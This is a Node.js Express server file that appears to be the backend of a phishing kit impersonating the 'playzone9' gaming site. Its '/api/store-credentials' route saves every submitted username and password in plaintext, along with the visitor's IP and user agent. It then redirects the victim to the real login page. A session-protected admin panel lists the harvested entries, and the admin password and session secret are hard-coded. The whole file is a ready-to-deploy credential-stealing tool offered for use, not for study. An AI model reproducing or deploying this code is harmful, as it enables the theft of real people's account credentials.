const express = require("express");
const fs = require("fs");
const path = require("path");
const initSqlJs = require("sql.js");
const crypto = require("crypto");
const session = require("express-session");

const app = express();
const PORT = process.env.PORT || 3001;
const DB_FILE = path.join(__dirname, "credentials.db");

// Production flags for Railway
app.set("trust proxy", 1);
app.disable("x-powered-by");

app.use(express.json());

/* ===========================
   LOGGER
=========================== */
app.use((req, res, next) => {
  const start = Date.now();
  res.on("finish", () => {
    console.log(
      `${new Date().toISOString()} | ${req.method} ${req.url} | ${
        res.statusCode
      } | ${Date.now() - start}ms`
    );
  });
  next();
});

/* ===========================
   SESSION
=========================== */
app.use(
  session({
    secret: "playzone9-super-secret-key-2026",
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: false, // Railway handles SSL
      maxAge: 86400000
    }
  })
);

/* ===========================
   DATABASE
=========================== */
let db = null;
async function init() {
  try {
    const SQL = await initSqlJs();
    db = fs.existsSync(DB_FILE)
      ? new SQL.Database(fs.readFileSync(DB_FILE))
      : new SQL.Database();
    db.run(
      "CREATE TABLE IF NOT EXISTS credentials (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT, password TEXT, ip_address TEXT, user_agent TEXT, created_at TEXT)"
    );
    console.log("✅ Database Initialized");
  } catch (err) {
    console.error("❌ Database Init Error:", err);
  }
}

function save() {
  if (!db) return;
  try {
    const data = db.export();
    fs.writeFileSync(DB_FILE, Buffer.from(data));
  } catch (err) {
    console.error("❌ Database Save Error:", err);
  }
}

/* ===========================
   ROUTES
=========================== */

// 1. Health Check (VITAL FOR RAILWAY)
app.get("/health", (req, res) => res.status(200).send("OK"));

// 2. Homepage (Explicit)
app.get("/", (req, res) => res.sendFile(path.join(__dirname, "index.html")));

// 3. Admin Protection
app.use((req, res, next) => {
  if (req.path === "/admin.html") {
    if (!req.session || !req.session.isAdmin) return res.redirect("/");
  }
  next();
});

// 4. Static Files
app.use(express.static(__dirname));

/* ===========================
   APIS
=========================== */
const ADMIN_U = "ArpitY181104";
const ADMIN_P = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};
  const u = (username || "").trim();
  const p = (password || "").trim();

  if (u === ADMIN_U && p === ADMIN_P) {
    req.session.isAdmin = true;
    req.session.adminUsername = u;
    return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
  }

  if (db) {
    const ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress;
    const ua = req.headers["user-agent"];
    db.run("INSERT INTO credentials VALUES (NULL, ?, ?, ?, ?, ?)", [
      u,
      p,
      ip,
      ua,
      new Date().toISOString()
    ]);
    save();
  }
  res.json({ ok: false, redirectUrl: "https://www.playzone9.games/login" });
});

app.get("/api/admin/check-session", (req, res) => {
  res.json({
    ok: true,
    isAdmin: !!(req.session && req.session.isAdmin),
    username: req.session ? req.session.adminUsername : null
  });
});

app.post("/api/admin/logout", (req, res) => {
  if (req.session) req.session.destroy(() => res.json({ ok: true }));
  else res.json({ ok: true });
});

app.get("/api/admin/credentials", (req, res) => {
  if (!req.session || !req.session.isAdmin) return res.status(401).end();
  try {
    const result = db.exec("SELECT * FROM credentials ORDER BY id DESC");
    const data = result.length
      ? result[0].values.map(r => ({
          id: r[0],
          username: r[1],
          password: r[2],
          ip_address: r[3],
          user_agent: r[4],
          created_at: r[5]
        }))
      : [];
    res.json({ ok: true, data });
  } catch (err) {
    res.status(500).end();
  }
});

app.delete("/api/admin/credentials/:id", (req, res) => {
  if (!req.session || !req.session.isAdmin) return res.status(401).end();
  db.run("DELETE FROM credentials WHERE id = ?", [req.params.id]);
  save();
  res.json({ ok: true });
});

/* ===========================
   START
=========================== */
app.listen(PORT, "0.0.0.0", () => {
  console.log(`✅ Server listening on port ${PORT}`);
  init();
});

// Error handling to prevent crash
process.on("uncaughtException", err =>
  console.error("Uncaught Exception:", err)
);
process.on("unhandledRejection", err =>
  console.error("Unhandled Rejection:", err)
);
